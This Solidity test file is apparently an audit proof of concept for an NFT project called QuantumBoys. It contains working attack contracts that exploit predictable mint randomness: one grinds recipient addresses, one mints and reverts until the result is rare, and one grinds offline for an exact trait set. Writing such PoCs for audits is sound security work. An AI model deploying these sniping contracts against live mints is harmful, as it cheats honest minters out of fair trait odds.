// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {SealFactory} from "../../src/seal/SealFactory.sol";
import {QuantumBoys} from "../../src/QuantumBoys.sol";
import {QuantumBoysRenderer} from "../../src/QuantumBoysRenderer.sol";

/// The "rare" look used below: Qubit eyes (3), Open mouth (2), Round head (1). 1 in 24 by chance.
abstract contract RareLook {
    QuantumBoysRenderer internal immutable r;

    constructor(QuantumBoysRenderer r_) {
        r = r_;
    }

    function _rare(bytes32 seed) internal view returns (bool) {
        QuantumBoysRenderer.Traits memory t = r.traits(seed);
        return t.eyes == 3 && t.mouth == 2 && t.head == 1;
    }
}

/// Attack 1: an ordinary minter (no block-producer power) grinds the RECIPIENT inside the mint
/// transaction. Candidates are counterfactual Seal addresses for the attacker's own Falcon key,
/// varied only by the backup-key hash (never proven at createSeal, so it works as a free salt).
contract RecipientSniper is RareLook {
    QuantumBoys internal immutable boys;
    SealFactory internal immutable factory;
    bytes32 internal immutable keyHash;
    uint256 public nextCandidate;

    error NoHit();

    constructor(QuantumBoys boys_, QuantumBoysRenderer r_, SealFactory f_, bytes32 keyHash_) RareLook(r_) {
        boys = boys_;
        factory = f_;
        keyHash = keyHash_;
    }

    function backupPk(uint256 i) public pure returns (bytes memory) {
        return abi.encode("attacker backup key", i);
    }

    /// Mints one Boy only if some candidate address gets the rare look; otherwise reverts (gas only).
    function snipe(uint256 tries) external payable returns (uint256 id, uint256 idx, address to) {
        id = boys.totalMinted() + 1;
        uint256 n = nextCandidate;
        for (uint256 i; i < tries; ++i) {
            to = factory.sealAddress(keyHash, 2, keccak256(backupPk(n + i)));
            // exactly what QuantumBoys.mint computes: every input is readable right here
            if (_rare(keccak256(abi.encode(block.prevrandao, id, to)))) {
                nextCandidate = n + i + 1;
                boys.mint{value: msg.value}(to, 1);
                return (id, n + i, to);
            }
        }
        revert NoHit();
    }
}

/// Attack 2: mint, read the seed that mint just wrote, revert unless the Boy is rare.
contract RerollSniper is RareLook {
    QuantumBoys internal immutable boys;

    error NotRare();

    constructor(QuantumBoys boys_, QuantumBoysRenderer r_) RareLook(r_) {
        boys = boys_;
    }

    function mintOrRevert() external payable returns (uint256 id) {
        id = boys.totalMinted() + 1;
        boys.mint{value: msg.value}(address(this), 1);
        if (r.traits(boys.seedOf(id)).eyes != 3) revert NotRare(); // keep Qubit eyes only
    }
}

contract TraitsChoosableByAnyMinterPoC is Base {
    bytes attackerPk = bytes("attacker falcon public key");
    address attacker = makeAddr("attacker");

    function setUp() public override {
        super.setUp();
        vm.deal(attacker, 100 ether);
        vm.warp(mintStart);
    }

    /// New block with fresh randomness that nobody in the test controls.
    function _newBlock(uint256 salt) internal {
        vm.roll(vm.getBlockNumber() + 1);
        vm.prevrandao(keccak256(abi.encode("beacon randomness", salt)));
    }

    /// Lets the PoC also judge a fixed contract: if the contract has a later `reveal(id)`, call it
    /// a couple of blocks after the mint, so we score the FINAL traits. Without reveal() the call
    /// fails and is ignored, and the extra block changes nothing.
    function _settle(uint256 id) internal {
        vm.roll(vm.getBlockNumber() + 1);
        (bool ok,) = address(boys).call(abi.encodeWithSignature("reveal(uint256)", id));
        ok; // ignored on purpose
    }

    function _isRare(uint256 id) internal view returns (bool) {
        QuantumBoysRenderer.Traits memory t = renderer.traits(boys.seedOf(id));
        return t.eyes == 3 && t.mouth == 2 && t.head == 1;
    }

    /// 30 blocks, one snipe and one honest mint per block. The sniper gets the 1-in-24 look every
    /// single time; the honest minter gets it at the base rate. Then the attacker deploys the Seal
    /// at a sniped address, so the rare Boy ends up sealed in a wallet the attacker controls.
    function test_anyMinter_grindsRecipient_rareEveryTime() public {
        RecipientSniper s = new RecipientSniper(boys, renderer, factory, keccak256(attackerPk));
        uint256 rounds = 30;
        uint256[] memory sniped = new uint256[](rounds);
        uint256[] memory idx = new uint256[](rounds);
        uint256[] memory honest = new uint256[](rounds);
        uint256 gasMax;

        for (uint256 i; i < rounds; ++i) {
            _newBlock(i);
            vm.prank(attacker);
            uint256 g = gasleft();
            (sniped[i], idx[i],) = s.snipe{value: 0.015 ether}(400);
            g -= gasleft();
            if (g > gasMax) gasMax = g;
            honest[i] = boys.totalMinted() + 1;
            vm.prank(bob);
            boys.mint{value: 0.015 ether}(bob, 1);
            _newBlock(1000 + i);
            _settle(sniped[i]);
            _settle(honest[i]);
        }

        uint256 sniperRare;
        uint256 honestRare;
        for (uint256 i; i < rounds; ++i) {
            if (_isRare(sniped[i])) ++sniperRare;
            if (_isRare(honest[i])) ++honestRare;
        }
        emit log_named_uint("sniper rare Boys (of 30)", sniperRare);
        emit log_named_uint("honest rare Boys (of 30)", honestRare);
        emit log_named_uint("max gas for one snipe incl. mint", gasMax);

        assertEq(sniperRare, rounds, "any minter picks the 1-in-24 look every time");
        assertLe(honestRare, rounds / 6, "honest minter only gets the base rate");

        // The sniped address is a real, usable Seal of the attacker's: create it and the rare
        // Boy is sealed under the attacker's Falcon key.
        Seal seal = _sealFor(attackerPk, s.backupPk(idx[0]));
        assertEq(boys.ownerOf(sniped[0]), address(seal));
        assertTrue(boys.isSealed(sniped[0]));
    }

    /// Mint-and-revert: the attacker keeps only Qubit-eyed Boys, losing nothing but gas otherwise.
    function test_anyMinter_mintOrRevert_keepsOnlyRare() public {
        RerollSniper s = new RerollSniper(boys, renderer);
        uint256[] memory got = new uint256[](40);
        uint256 hits;
        uint256 tries = 40;
        for (uint256 i; i < tries; ++i) {
            _newBlock(500 + i);
            vm.prank(attacker);
            try s.mintOrRevert{value: 0.015 ether}() returns (uint256 id) {
                got[hits++] = id;
            } catch {}
            _newBlock(1500 + i);
            if (hits > 0) _settle(got[hits - 1]);
        }
        emit log_named_uint("attempts", tries);
        emit log_named_uint("Boys kept", hits);
        assertGe(hits, 5, "the reroll lands several Boys");
        assertEq(boys.balanceOf(address(s)), hits);
        for (uint256 k; k < hits; ++k) {
            assertEq(renderer.traits(boys.seedOf(got[k])).eyes, 3, "every Boy kept has Qubit eyes");
        }
    }

    /// Offline grind: with this block's prevrandao and the next id known, grind backup-key hashes
    /// until the counterfactual Seal address gives an EXACT look (hue, eyes, mouth, head): 1 in 6,144.
    function test_anyMinter_offlineGrind_exactLook_intoOwnSeal() public {
        bytes32 rnd = keccak256("prevrandao of the target block (public one slot ahead)");
        uint256 id = boys.totalMinted() + 1;
        bytes32 keyHash = keccak256(attackerPk);
        uint8 wantHueByte = 200; // hue 281
        address target;
        bytes memory backup;
        uint256 tries;
        for (uint256 i; i < 200_000; ++i) {
            bytes memory b = abi.encode("attacker backup key", i);
            address cand = factory.sealAddress(keyHash, SLH, keccak256(b));
            bytes32 seed = keccak256(abi.encode(rnd, id, cand));
            QuantumBoysRenderer.Traits memory t = renderer.traits(seed);
            if (uint8(seed[0]) == wantHueByte && t.eyes == 3 && t.mouth == 2 && t.head == 1) {
                target = cand;
                backup = b;
                tries = i + 1;
                break;
            }
        }
        assertTrue(target != address(0), "found");
        emit log_named_uint("offline tries for an exact 1-in-6144 look", tries);

        _newBlock(0);
        vm.prevrandao(rnd);
        vm.prank(attacker);
        boys.mint{value: 0.015 ether}(target, 1);
        _newBlock(1);
        _settle(id);

        Seal seal = _sealFor(attackerPk, backup);
        assertEq(address(seal), target);
        assertTrue(boys.isSealed(id));
        QuantumBoysRenderer.Traits memory got = renderer.traits(boys.seedOf(id));
        assertEq(got.hue, 281, "exact hue chosen");
        assertEq(got.eyes, 3);
        assertEq(got.mouth, 2);
        assertEq(got.head, 1);
    }
}
